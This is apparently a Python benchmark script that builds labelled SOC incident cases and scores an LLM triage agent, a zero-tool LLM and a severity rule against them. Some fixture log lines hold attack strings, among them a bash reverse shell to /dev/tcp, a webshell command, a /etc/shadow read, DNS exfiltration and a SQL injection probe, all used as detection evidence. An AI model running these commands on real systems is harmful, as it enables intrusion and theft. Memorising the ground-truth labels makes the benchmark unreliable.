from __future__ import annotations

import argparse
import copy
import csv
import datetime as dt
import json
import os
import sys
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from app.agent_investigator import (  # noqa: E402
    VALID_VERDICTS,
    _incident_context_text,
    investigate_incident_agentic,
)
from app.config import Settings  # noqa: E402
from app.llm_client import OpenAICompatibleLLMClient, extract_json_object  # noqa: E402
from app.models import Incident, Severity  # noqa: E402
from app.wazuh_adapter import WazuhAdapter  # noqa: E402


def _load_env_file(path: Path) -> None:
    if not path.is_file():
        return
    for line in path.read_text(encoding="utf-8").splitlines():
        s = line.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        v = v.strip()
        if k and k not in os.environ:
            os.environ[k] = v


class BenchmarkIndexer:
    """In-memory Wazuh 5.0 Indexer supporting term, range, ids, bool.must, and .ds- streams."""

    def __init__(self) -> None:
        self.docs: dict[tuple[str, str], dict[str, Any]] = {}

    def ensure_soc_indices(self) -> None:
        pass

    def get_doc(self, index_name: str, doc_id: str) -> dict[str, Any] | None:
        src = self.docs.get((index_name, doc_id))
        if src is None:
            return None
        return {
            "_index": index_name,
            "_id": doc_id,
            "found": True,
            "_source": copy.deepcopy(src),
        }

    def index_doc(
        self,
        index_name: str,
        doc_id: str,
        body: dict[str, Any],
        refresh: bool = True,
    ) -> dict[str, Any]:
        self.docs[(index_name, doc_id)] = copy.deepcopy(body)
        return {"_index": index_name, "_id": doc_id}

    def update_finding_case(
        self, backing_index: str, doc_id: str, case_obj: dict[str, Any]
    ) -> dict[str, Any]:
        doc = self.docs.setdefault((backing_index, doc_id), {})
        doc.setdefault("wazuh", {})["case"] = copy.deepcopy(case_obj)
        return {"result": "updated"}

    @staticmethod
    def _match_index(idx: str, pattern: str) -> bool:
        if pattern.endswith("*"):
            p = pattern[:-1]
            return idx.startswith(p) or idx.startswith(f".ds-{p}")
        return idx == pattern

    @staticmethod
    def _get_nested(src: dict[str, Any], dotted: str) -> Any:
        cur: Any = src
        for part in dotted.split("."):
            if not isinstance(cur, dict):
                return None
            cur = cur.get(part)
        return cur

    def _matches(self, doc_id: str, src: dict[str, Any], query: dict[str, Any]) -> bool:
        if "match_all" in query:
            return True
        if "ids" in query:
            return doc_id in set(query["ids"].get("values") or [])
        if "term" in query:
            field, expected = next(iter(query["term"].items()))
            return self._get_nested(src, field) == expected
        if "range" in query:
            field, conds = next(iter(query["range"].items()))
            val = self._get_nested(src, field)
            if val is None:
                return False
            if "gte" in conds and str(val) < str(conds["gte"]):
                return False
            if "lte" in conds and str(val) > str(conds["lte"]):
                return False
            return True
        if "bool" in query:
            for sub in query["bool"].get("must") or []:
                if not self._matches(doc_id, src, sub):
                    return False
            return True
        return True

    def search(
        self,
        index_pattern: str,
        query: dict[str, Any],
        size: int = 500,
        sort: Any = None,
    ) -> list[dict[str, Any]]:
        out: list[dict[str, Any]] = []
        for (idx, did), src in list(self.docs.items()):  # a copy: agents may run in parallel
            if not self._match_index(idx, index_pattern):
                continue
            if self._matches(did, src, query):
                out.append({"_index": idx, "_id": did, "_source": copy.deepcopy(src)})
        if sort and isinstance(sort, list) and "@timestamp" in sort[0]:
            rev = sort[0]["@timestamp"] == "desc"
            out.sort(key=lambda h: str((h.get("_source") or {}).get("@timestamp") or ""), reverse=rev)
        return out[:size]


@dataclass
class BenchCase:
    case_id: str
    suite: str  # "A_diagnostic" or "B_aitads_real"
    ground_truth: str  # likely_true_positive | likely_false_positive | needs_analyst
    description: str
    incident: Incident
    indexer: BenchmarkIndexer
    smoking_gun_ids: list[str] = field(default_factory=list)


def _ts(dt_obj: dt.datetime) -> str:
    return dt_obj.astimezone(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _mk_finding(
    idx: BenchmarkIndexer,
    stream_idx: str,
    doc_id: str,
    timestamp: str,
    host: str,
    source_ip: str,
    severity: str,
    title: str,
    original: str,
    source: str = "Wazuh",
    action: str = "alert",
    outcome: str = "unknown",
    user: str | None = None,
) -> None:
    doc: dict[str, Any] = {
        "@timestamp": timestamp,
        "event": {
            "action": action,
            "outcome": outcome,
            "original": original,
        },
        "source": {"ip": source_ip},
        "wazuh": {
            "agent": {"id": "001", "name": host},
            "integration": {
                "name": "suricata" if source == "Suricata" else "wazuh",
                "category": "network-activity" if source == "Suricata" else "access-management",
            },
            "rule": {"id": f"r-{doc_id}", "title": title, "level": severity},
        },
    }
    if user:
        doc["user"] = {"name": user}
    idx.docs[(stream_idx, doc_id)] = doc


def _mk_event(
    idx: BenchmarkIndexer,
    stream_idx: str,
    doc_id: str,
    timestamp: str,
    host: str,
    source_ip: str,
    original: str,
    action: str = "event",
    outcome: str = "success",
    integration: str = "system",
) -> None:
    idx.docs[(stream_idx, doc_id)] = {
        "@timestamp": timestamp,
        "event": {"action": action, "outcome": outcome, "original": original},
        "source": {"ip": source_ip},
        "wazuh": {
            "agent": {"id": "001", "name": host},
            "integration": {"name": integration, "category": "system-activity"},
        },
    }


def _mk_inc(
    inc_id: str,
    title: str,
    severity: Severity,
    host: str,
    source_ip: str,
    first_seen: str,
    last_seen: str,
    anchor_idx: str,
    anchor_id: str,
    member_ids: list[str],
    sources: list[str],
    top_types: list[str],
    mixed: bool = False,
    mixed_reason: str | None = None,
) -> Incident:
    return Incident(
        id=inc_id,
        title=title,
        summary=(
            f"{len(member_ids)} alarm | Hostlar: {host} | "
            f"Zaman: {first_seen} - {last_seen} | Severity: {severity} | "
            f"Turler: {', '.join(top_types)}"
        ),
        severity=severity,
        verdict="needs_analyst",
        confidence=0.0,
        rawAlertCount=len(member_ids),
        sources=sources,
        host=host,
        hosts=[host],
        sourceIp=source_ip,
        topAlertTypes=top_types,
        firstSeen=first_seen,
        lastSeen=last_seen,
        groupingMethod="AlertBERT",
        caseStatus="active",
        anchorFindingId=anchor_id,
        anchorFindingIndex=anchor_idx,
        memberFindingIds=member_ids,
        mixedClusterWarning=mixed,
        mixedClusterReason=mixed_reason,
        updatedAt=last_seen,
    )


def build_suite_a() -> list[BenchCase]:
    """10 hard diagnostic cases where metadata alone misleads without tool calls."""
    cases: list[BenchCase] = []
    f_acc = ".ds-wazuh-findings-v5-access-management-000001"
    f_app = ".ds-wazuh-findings-v5-applications-000001"
    f_net = ".ds-wazuh-findings-v5-network-activity-000001"
    e_sys = ".ds-wazuh-events-v5-system-activity-000001"
    e_app = ".ds-wazuh-events-v5-applications-000001"
    e_net = ".ds-wazuh-events-v5-network-activity-000001"
    e_acc = ".ds-wazuh-events-v5-access-management-000001"
    t0 = dt.datetime(2026, 12, 20, 10, 0, 0, tzinfo=dt.timezone.utc)

    # DIAG-01: medium SSH fail burst in cluster; OUT-OF-CLUSTER /etc/shadow + authorized_keys write
    idx = BenchmarkIndexer()
    mems = []
    for i in range(10):
        did = f"F-D01-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_acc, did, _ts(t0 + dt.timedelta(seconds=i * 15)), "auth-01",
            "198.51.100.77", "medium", "SSH authentication failure",
            f"sshd: Failed password for invalid user ops{i} from 198.51.100.77",
            action="ssh_login", outcome="failure",
        )
    _mk_event(
        idx, e_sys, "E-D01-SHADOW", _ts(t0 + dt.timedelta(seconds=210)), "auth-01",
        "198.51.100.77",
        "auditd: user=svc_app src=198.51.100.77 read /etc/shadow and wrote /root/.ssh/authorized_keys",
        action="file_access", outcome="success", integration="auditd",
    )
    inc = _mk_inc(
        "DIAG-01", "SSH authentication failure", "medium", "auth-01", "198.51.100.77",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=135)), f_acc, "F-D01-0", mems,
        ["Wazuh"], ["SSH authentication failure"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-01", "A_diagnostic", "likely_true_positive", "Medium SSH fails + out-of-cluster /etc/shadow write", inc, idx, ["E-D01-SHADOW"]))

    # DIAG-02: medium dirb 404s in cluster; OUT-OF-CLUSTER POST /uploads/shell.php 200
    idx = BenchmarkIndexer()
    mems = []
    for i in range(25):
        did = f"F-D02-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_app, did, _ts(t0 + dt.timedelta(seconds=i * 6)), "portal-01",
            "203.0.113.55", "medium", "Web directory enumeration (dirb)",
            f'203.0.113.55 "GET /admin_{i} HTTP/1.1" 404 162 "dirb/2.22"',
            action="http_request", outcome="failure",
        )
    _mk_event(
        idx, e_app, "E-D02-SHELL", _ts(t0 + dt.timedelta(seconds=190)), "portal-01",
        "203.0.113.55",
        '203.0.113.55 "POST /uploads/shell.php HTTP/1.1" 200 2410 "curl/8.5.0" cmd=whoami',
        action="http_request", outcome="success", integration="nginx",
    )
    inc = _mk_inc(
        "DIAG-02", "Web directory enumeration (dirb)", "medium", "portal-01", "203.0.113.55",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=144)), f_app, "F-D02-0", mems,
        ["Wazuh"], ["Web directory enumeration (dirb)"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-02", "A_diagnostic", "likely_true_positive", "Medium dirb 404s + out-of-cluster webshell HTTP 200", inc, idx, ["E-D02-SHELL"]))

    # DIAG-03: low DNS queries in cluster; OUT-OF-CLUSTER DB archive + base64 exfil
    idx = BenchmarkIndexer()
    mems = []
    for i in range(8):
        did = f"F-D03-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_net, did, _ts(t0 + dt.timedelta(seconds=i * 20)), "db-02",
            "10.0.2.44", "low", "Unusual DNS TXT query volume",
            f"Suricata DNS TXT query aGVsbG8{i}.exfil.example.net from 10.0.2.44",
            source="Suricata", action="dns", outcome="success",
        )
    _mk_event(
        idx, e_sys, "E-D03-EXFIL", _ts(t0 - dt.timedelta(seconds=45)), "db-02",
        "10.0.2.44",
        "auditd: exec tar czf /tmp/customer_db.sql.gz /var/lib/mysql && base64 exfil via DNS",
        action="process_start", outcome="success", integration="auditd",
    )
    inc = _mk_inc(
        "DIAG-03", "Unusual DNS TXT query volume", "low", "db-02", "10.0.2.44",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=140)), f_net, "F-D03-0", mems,
        ["Suricata"], ["Unusual DNS TXT query volume"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-03", "A_diagnostic", "likely_true_positive", "Low DNS queries + out-of-cluster DB dump exfil", inc, idx, ["E-D03-EXFIL"]))

    # DIAG-04: mixed cluster (benign mail + visudo/reverse shell)
    idx = BenchmarkIndexer()
    mems = ["F-D04-M0", "F-D04-M1", "F-D04-REVSHELL"]
    _mk_finding(idx, f_acc, "F-D04-M0", _ts(t0), "mail-01", "10.0.3.12", "low", "Dovecot IMAP login", "dovecot: imap-login normal session", action="mail_login", outcome="success")
    _mk_finding(idx, f_acc, "F-D04-M1", _ts(t0 + dt.timedelta(seconds=10)), "mail-01", "10.0.3.12", "low", "Postfix mail queued", "postfix: queued message ok", action="mail", outcome="success")
    _mk_finding(idx, f_acc, "F-D04-REVSHELL", _ts(t0 + dt.timedelta(seconds=25)), "mail-01", "10.0.3.12", "high", "Privilege escalation & reverse shell", "bash -i >& /dev/tcp/198.51.100.99/4444 0>&1 after /etc/sudoers modification", action="exec", outcome="success")
    inc = _mk_inc(
        "DIAG-04", "Dovecot IMAP login", "high", "mail-01", "10.0.3.12",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=25)), f_acc, "F-D04-REVSHELL", mems,
        ["Wazuh"], ["Dovecot IMAP login", "Postfix mail queued", "Privilege escalation & reverse shell"],
        mixed=True, mixed_reason="Saldırı ve normal-benzeri alarm tipleri aynı kümede",
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-04", "A_diagnostic", "likely_true_positive", "Mixed benign mail + reverse shell", inc, idx, ["F-D04-REVSHELL"]))

    # DIAG-05: unfamiliar internal SMB scan (0 history) + out-of-cluster unauthorized service install
    idx = BenchmarkIndexer()
    mems = []
    for i in range(6):
        did = f"F-D05-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_net, did, _ts(t0 + dt.timedelta(seconds=i * 15)), "filesrv-01",
            "10.0.1.50", "high", "Internal SMB lateral scan",
            f"Suricata SMB port 445 sweep from unknown host 10.0.1.50 -> 10.0.2.{10+i}",
            source="Suricata", action="alert", outcome="success",
        )
    _mk_event(
        idx, e_sys, "E-D05-SVC", _ts(t0 + dt.timedelta(seconds=120)), "filesrv-01",
        "10.0.1.50",
        "auditd: unauthorized systemd unit evil_persist.service created and started by remote admin session from 10.0.1.50",
        action="service_create", outcome="success", integration="auditd",
    )
    inc = _mk_inc(
        "DIAG-05", "Internal SMB lateral scan", "high", "filesrv-01", "10.0.1.50",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=75)), f_net, "F-D05-0", mems,
        ["Suricata"], ["Internal SMB lateral scan"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-05", "A_diagnostic", "likely_true_positive", "Unknown SMB scan (0 history) + unauthorized persistence", inc, idx, ["E-D05-SVC"]))

    # DIAG-06: HIGH severity authorized weekly Nessus scan (6 recurring past scans) -> FP
    idx = BenchmarkIndexer()
    mems = []
    for i in range(10):
        did = f"F-D06-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_net, did, _ts(t0 + dt.timedelta(seconds=i * 10)), "app-01",
            "10.0.9.10", "high", "Aggressive vulnerability port scan",
            f"Suricata alert: scheduled Nessus vulnerability scanner 10.0.9.10 -> app-01 port {80+i*100}",
            source="Suricata", action="alert", outcome="unknown",
        )
    guns = []
    for w in range(1, 7):
        gid = f"H-D06-{w}"
        guns.append(gid)
        _mk_event(
            idx, e_net, gid, _ts(t0 - dt.timedelta(days=w * 4)), "app-01",
            "10.0.9.10", f"authorized nessus weekly vulnerability scan run #{w} (ticket CHG-4410)",
            action="flow", outcome="success", integration="suricata",
        )
    inc = _mk_inc(
        "DIAG-06", "Aggressive vulnerability port scan", "high", "app-01", "10.0.9.10",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=90)), f_net, "F-D06-0", mems,
        ["Suricata"], ["Aggressive vulnerability port scan"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-06", "A_diagnostic", "likely_false_positive", "High-sev authorized Nessus scanner (6 past runs)", inc, idx, guns))

    # DIAG-07: MEDIUM SSH warnings from CI/Ansible deploy (8 recurring daily runs) -> FP
    idx = BenchmarkIndexer()
    mems = []
    for i in range(8):
        did = f"F-D07-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_acc, did, _ts(t0 + dt.timedelta(seconds=i * 12)), "web-02",
            "10.0.5.20", "medium", "Multiple SSH sessions from internal host",
            "sshd: Accepted publickey for ansible-deploy from 10.0.5.20",
            action="ssh_login", outcome="success", user="ansible-deploy",
        )
    guns = []
    for d in range(1, 9):
        gid = f"H-D07-{d}"
        guns.append(gid)
        _mk_event(
            idx, e_acc, gid, _ts(t0 - dt.timedelta(days=d)), "web-02",
            "10.0.5.20", f"CI/Ansible routine deploy job day-{d} (key ansible-deploy)",
            action="ssh_login", outcome="success", integration="sshd",
        )
    inc = _mk_inc(
        "DIAG-07", "Multiple SSH sessions from internal host", "medium", "web-02", "10.0.5.20",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=84)), f_acc, "F-D07-0", mems,
        ["Wazuh"], ["Multiple SSH sessions from internal host"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-07", "A_diagnostic", "likely_false_positive", "Medium CI/Ansible SSH bursts (8 daily runs)", inc, idx, guns))

    # DIAG-08: LOW scheduled SMB/NFS backup scan (5 recurring daily flows) -> FP
    idx = BenchmarkIndexer()
    mems = []
    for i in range(12):
        did = f"F-D08-{i}"
        mems.append(did)
        port = 445 if i % 2 == 0 else 2049
        _mk_finding(
            idx, f_net, did, _ts(t0 + dt.timedelta(seconds=i * 18)), "db-01",
            "10.0.1.25", "low", "Internal SMB/NFS port scan",
            f"Suricata alert: Internal backup host 10.0.1.25 -> 10.0.2.21:{port}",
            source="Suricata", action="alert", outcome="success",
        )
    guns = []
    for d in range(1, 6):
        gid = f"H-D08-{d}"
        guns.append(gid)
        _mk_event(
            idx, e_net, gid, _ts(t0 - dt.timedelta(days=d)), "db-01",
            "10.0.1.25", f"scheduled backup job 10.0.1.25 -> 10.0.2.21:445 FIN (day-{d})",
            action="flow", outcome="success", integration="suricata",
        )
    inc = _mk_inc(
        "DIAG-08", "Internal SMB/NFS port scan", "low", "db-01", "10.0.1.25",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=198)), f_net, "F-D08-0", mems,
        ["Suricata"], ["Internal SMB/NFS port scan"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-08", "A_diagnostic", "likely_false_positive", "Low scheduled SMB/NFS backup (5 daily runs)", inc, idx, guns))

    # DIAG-09: HIGH SQLi/XSS WAF signature alerts from internal canary probe (7 daily runs, all 403) -> FP
    idx = BenchmarkIndexer()
    mems = []
    for i in range(6):
        did = f"F-D09-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_app, did, _ts(t0 + dt.timedelta(seconds=i * 10)), "waf-01",
            "10.0.8.8", "high", "SQL Injection / XSS signature detected",
            "WAF synthetic canary probe GET /healthcheck?q=1'OR'1'='1 HTTP/1.1 403 Blocked",
            action="http_request", outcome="failure",
        )
    guns = []
    for d in range(1, 8):
        gid = f"H-D09-{d}"
        guns.append(gid)
        _mk_event(
            idx, e_app, gid, _ts(t0 - dt.timedelta(days=d)), "waf-01",
            "10.0.8.8", f"synthetic WAF healthcheck canary probe day-{d} HTTP 403 expected",
            action="http_request", outcome="failure", integration="nginx",
        )
    inc = _mk_inc(
        "DIAG-09", "SQL Injection / XSS signature detected", "high", "waf-01", "10.0.8.8",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=50)), f_app, "F-D09-0", mems,
        ["Wazuh"], ["SQL Injection / XSS signature detected"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-09", "A_diagnostic", "likely_false_positive", "High-sev internal WAF canary probe (7 daily runs, 403)", inc, idx, guns))

    # DIAG-10: Ambiguous — unfamiliar IP, 4 SSH failures, NO success, NO history, NO post-compromise -> needs_analyst
    idx = BenchmarkIndexer()
    mems = []
    for i in range(4):
        did = f"F-D10-{i}"
        mems.append(did)
        _mk_finding(
            idx, f_acc, did, _ts(t0 + dt.timedelta(seconds=i * 30)), "bastion-01",
            "192.0.2.88", "medium", "SSH authentication failure",
            f"sshd: Failed password for user jdoe from 192.0.2.88 (attempt {i+1})",
            action="ssh_login", outcome="failure", user="jdoe",
        )
    inc = _mk_inc(
        "DIAG-10", "SSH authentication failure", "medium", "bastion-01", "192.0.2.88",
        _ts(t0), _ts(t0 + dt.timedelta(seconds=90)), f_acc, "F-D10-0", mems,
        ["Wazuh"], ["SSH authentication failure"],
    )
    idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
    cases.append(BenchCase("DIAG-10", "A_diagnostic", "needs_analyst", "Ambiguous 4 SSH failures (typo vs probe, no success/history)", inc, idx, []))

    return cases


def _parse_aitads_ts(val: Any) -> float | None:
    if val is None:
        return None
    try:
        return float(val)
    except (TypeError, ValueError):
        pass
    try:
        return dt.datetime.fromisoformat(str(val).replace("Z", "+00:00")).timestamp()
    except ValueError:
        return None


def _load_labels(labels_path: Path) -> dict[str, list[tuple[float, float, str]]]:
    out: dict[str, list[tuple[float, float, str]]] = {}
    with labels_path.open("r", encoding="utf-8-sig", newline="") as f:
        for row in csv.DictReader(f):
            s = row["scenario"].strip().lower()
            a = row["attack"].strip().lower()
            st = _parse_aitads_ts(row["start"])
            en = _parse_aitads_ts(row["end"])
            if st is not None and en is not None:
                out.setdefault(s, []).append((st, en, a))
    for s in out:
        out[s].sort(key=lambda x: x[0])
    return out


def _aitads_host(rec: dict[str, Any]) -> str:
    pre = str((rec.get("predecoder") or {}).get("hostname") or "").strip().lower()
    if pre:
        return pre
    loc = str(rec.get("location") or "").lower()
    if "suricata" in loc:
        return "suricata-sensor"
    if "intranet" in loc:
        return "intranet-server"
    if "apache" in loc or "nginx" in loc:
        return "webserver"
    return "ait-host"


def _aitads_level_to_sev(level: Any) -> Severity:
    try:
        lv = int(level)
    except (TypeError, ValueError):
        return "medium"
    if lv >= 12:
        return "critical"
    if lv >= 9:
        return "high"
    if lv >= 5:
        return "medium"
    return "low"


def _aitads_rec_to_doc(rec: dict[str, Any], ts_iso: str, host: str, src_ip: str) -> tuple[str, dict[str, Any]]:
    rule = rec.get("rule") or {}
    loc = str(rec.get("location") or "").lower()
    data = rec.get("data") or {}
    alert_obj = data.get("alert") or {}
    is_suri = "suricata" in loc or "eve.json" in loc or bool(alert_obj.get("signature"))
    stream = ".ds-wazuh-findings-v5-network-activity-000001" if is_suri else ".ds-wazuh-findings-v5-access-management-000001"
    title = str(alert_obj.get("signature") or rule.get("description") or "AIT-ADS alert")
    sev = _aitads_level_to_sev(rule.get("level"))
    orig = str(rec.get("full_log") or title)[:220]
    doc = {
        "@timestamp": ts_iso,
        "event": {"action": str(data.get("event_type") or "alert"), "outcome": "unknown", "original": orig},
        "source": {"ip": src_ip},
        "wazuh": {
            "agent": {"id": "001", "name": host},
            "integration": {
                "name": "suricata" if is_suri else str((rec.get("decoder") or {}).get("name") or "wazuh"),
                "category": "network-activity" if is_suri else "access-management",
            },
            "rule": {"id": str(rule.get("id") or "ait"), "title": title, "level": sev},
        },
    }
    return stream, doc


def build_suite_b(data_dir: Path) -> list[BenchCase]:
    """6 real holdout cases from AIT-ADS (3 attack phases + 3 benign windows, real timestamps)."""
    raw_dir = data_dir / "raw"
    labels_path = data_dir / "labels.csv"
    if not raw_dir.is_dir() or not labels_path.is_file():
        return []

    labels = _load_labels(labels_path)
    cases: list[BenchCase] = []
    targets = [
        ("AIT-ATK-1", "wheeler", "wpscan", "likely_true_positive"),
        ("AIT-ATK-2", "wheeler", "dnsteal", "likely_true_positive"),
        ("AIT-ATK-3", "wilson", "cracking", "likely_true_positive"),
        ("AIT-BEN-1", "wheeler", "benign", "likely_false_positive"),
        ("AIT-BEN-2", "wilson", "benign", "likely_false_positive"),
        ("AIT-BEN-3", "santos", "benign", "likely_false_positive"),
    ]

    cache: dict[str, tuple[dict[str, list[tuple[float, dict[str, Any]]]], list[tuple[float, dict[str, Any]]]]] = {}
    for scen in ("wheeler", "wilson", "santos"):
        p = raw_dir / f"{scen}_wazuh.json"
        if not p.is_file():
            continue
        intervals = labels.get(scen, [])
        by_phase: dict[str, list[tuple[float, dict[str, Any]]]] = {}
        benign_all: list[tuple[float, dict[str, Any]]] = []
        with p.open("r", encoding="utf-8") as f:
            for line in f:
                if not line.strip():
                    continue
                try:
                    rec = json.loads(line)
                except json.JSONDecodeError:
                    continue
                if "fast.log" in str(rec.get("location") or "").lower():
                    continue
                ts = _parse_aitads_ts(rec.get("@timestamp") or rec.get("timestamp"))
                if ts is None:
                    continue
                phase = "benign"
                for st, en, atk in intervals:
                    if st <= ts <= en:
                        phase = atk
                        break
                    if st > ts:
                        break
                if phase == "benign":
                    if len(benign_all) < 4000:
                        benign_all.append((ts, rec))
                else:
                    lst = by_phase.setdefault(phase, [])
                    if len(lst) < 60:
                        lst.append((ts, rec))
        cache[scen] = (by_phase, benign_all)

    sev_rank = {"critical": 4, "high": 3, "medium": 2, "low": 1}
    for cid, scen, target_phase, gt in targets:
        if scen not in cache:
            continue
        by_phase, benign_all = cache[scen]
        if target_phase == "benign":
            if len(benign_all) < 30:
                continue
            # Use a late benign slice as the incident and earlier real benign records from same scenario as history
            window = benign_all[-15:]
            history_pool = [x for x in benign_all[:-15] if (window[0][0] - x[0]) > 3600][-10:]
        else:
            window = by_phase.get(target_phase, [])[:15]
            if len(window) < 5:
                # Fallback to largest available attack phase in this scenario
                if not by_phase:
                    continue
                target_phase, raw_list = max(by_phase.items(), key=lambda kv: len(kv[1]))
                window = raw_list[:15]
            history_pool = []

        idx = BenchmarkIndexer()
        member_ids: list[str] = []
        titles: list[str] = []
        hosts_seen: list[str] = []
        sources_seen: set[str] = set()
        max_sev: Severity = "low"
        anchor_idx = ""
        anchor_id = ""
        ts_list: list[str] = []

        # Dominant source IP fallback for AIT-ADS records missing src_ip
        first_host = _aitads_host(window[0][1])
        first_ip = str((window[0][1].get("data") or {}).get("src_ip") or (window[0][1].get("data") or {}).get("srcip") or "10.0.10.1")

        for i, (ts_f, rec) in enumerate(window):
            ts_iso = _ts(dt.datetime.fromtimestamp(ts_f, tz=dt.timezone.utc))
            host = _aitads_host(rec)
            src_ip = str((rec.get("data") or {}).get("src_ip") or (rec.get("data") or {}).get("srcip") or first_ip)
            stream, doc = _aitads_rec_to_doc(rec, ts_iso, host, src_ip)
            did = f"{cid}-F{i:02d}"
            idx.docs[(stream, did)] = doc
            member_ids.append(did)
            titles.append(doc["wazuh"]["rule"]["title"])
            hosts_seen.append(host)
            ts_list.append(ts_iso)
            sources_seen.add("Suricata" if "network-activity" in stream else "Wazuh")
            sev = doc["wazuh"]["rule"]["level"]
            if sev_rank.get(sev, 0) >= sev_rank.get(max_sev, 0):
                max_sev = sev
                anchor_idx = stream
                anchor_id = did

        # Place real earlier benign records (strictly real timestamps!) into events stream
        for j, (ts_f, rec) in enumerate(history_pool):
            ts_iso = _ts(dt.datetime.fromtimestamp(ts_f, tz=dt.timezone.utc))
            host = first_host
            orig = str(rec.get("full_log") or (rec.get("rule") or {}).get("description") or "benign")[:200]
            _mk_event(idx, ".ds-wazuh-events-v5-access-management-000001", f"{cid}-H{j:02d}", ts_iso, host, first_ip, orig, action="event", outcome="success")

        top_types = list(dict.fromkeys(titles))[:3]
        inc = _mk_inc(
            cid,
            top_types[0] if top_types else "AIT-ADS Alert",
            max_sev,
            first_host,
            first_ip,
            min(ts_list),
            max(ts_list),
            anchor_idx,
            anchor_id,
            member_ids,
            sorted(sources_seen),
            top_types,
        )
        inc.hosts = sorted(set(hosts_seen))
        idx.index_doc("soc-ai-incidents", inc.id, inc.model_dump())
        cases.append(
            BenchCase(
                cid,
                "B_aitads_real",
                gt,
                f"Real AIT-ADS {scen}:{target_phase} (n={len(window)}, hist={len(history_pool)})",
                inc,
                idx,
                [],
            )
        )
    return cases


def predict_severity_rule(inc: Incident) -> str:
    if inc.severity in ("critical", "high"):
        return "likely_true_positive"
    if inc.severity == "low":
        return "likely_false_positive"
    return "needs_analyst"


def predict_zero_tool_llm(client: OpenAICompatibleLLMClient, inc: Incident) -> tuple[str, float]:
    t0 = time.perf_counter()
    resp = client.chat(
        messages=[
            {
                "role": "system",
                "content": (
                    "Sen bir SOC analistisin. Hiçbir arama aracın yok; yalnızca verilen özet "
                    "metadataya göre karar ver. Yalnızca geçerli JSON döndür:\n"
                    '{"verdict": "likely_true_positive" | "likely_false_positive" | "needs_analyst", '
                    '"confidence": 0.0-0.99, "summary": "..."}'
                ),
            },
            {"role": "user", "content": _incident_context_text(inc)},
        ],
        tools=None,
        temperature=0.1,
        max_tokens=450,
    )
    elapsed = time.perf_counter() - t0
    obj = extract_json_object(resp.content) or {}
    v = str(obj.get("verdict") or "needs_analyst").strip()
    if v not in VALID_VERDICTS:
        v = "needs_analyst"
    return v, round(elapsed, 2)


def compute_metrics(rows: list[dict[str, Any]], key: str) -> dict[str, Any]:
    n = len(rows)
    if n == 0:
        return {}
    exact = sum(1 for r in rows if r[key] == r["gt"])
    tp = sum(1 for r in rows if r["gt"] == "likely_true_positive" and r[key] == "likely_true_positive")
    fp = sum(1 for r in rows if r["gt"] != "likely_true_positive" and r[key] == "likely_true_positive")
    fn = sum(1 for r in rows if r["gt"] == "likely_true_positive" and r[key] != "likely_true_positive")
    prec = tp / (tp + fp) if (tp + fp) > 0 else 0.0
    rec = tp / (tp + fn) if (tp + fn) > 0 else 0.0
    f1 = (2 * prec * rec / (prec + rec)) if (prec + rec) > 0 else 0.0

    true_fp_rows = [r for r in rows if r["gt"] == "likely_false_positive"]
    fp_false_alarm = (
        sum(1 for r in true_fp_rows if r[key] == "likely_true_positive") / len(true_fp_rows)
        if true_fp_rows
        else 0.0
    )
    fp_correct = (
        sum(1 for r in true_fp_rows if r[key] == "likely_false_positive") / len(true_fp_rows)
        if true_fp_rows
        else 0.0
    )
    out: dict[str, Any] = {
        "n": n,
        "exact_3class_acc": round(exact / n, 4),
        "exact_count": f"{exact}/{n}",
        "tp_precision": round(prec, 4),
        "tp_recall": round(rec, 4),
        "tp_f1": round(f1, 4),
        "fp_case_false_alarm_rate": round(fp_false_alarm, 4),
        "fp_case_correct_fp_rate": round(fp_correct, 4),
    }
    if key == "agentic":
        sg_rows = [r for r in rows if r.get("has_smoking_gun")]
        if sg_rows:
            out["smoking_gun_recall"] = round(
                sum(1 for r in sg_rows if r.get("smoking_gun_found")) / len(sg_rows), 4
            )
            out["smoking_gun_count"] = f"{sum(1 for r in sg_rows if r.get('smoking_gun_found'))}/{len(sg_rows)}"
        out["hallucinated_doc_rejections_total"] = sum(int(r.get("rejected_count") or 0) for r in rows)
        out["mean_latency_sec"] = round(sum(float(r.get("agentic_sec") or 0.0) for r in rows) / n, 2)
        out["mean_tools_called"] = round(sum(int(r.get("tools_count") or 0) for r in rows) / n, 2)
    elif key == "zero_tool":
        out["mean_latency_sec"] = round(sum(float(r.get("zero_sec") or 0.0) for r in rows) / n, 2)
    return out


def main() -> None:
    parser = argparse.ArgumentParser()
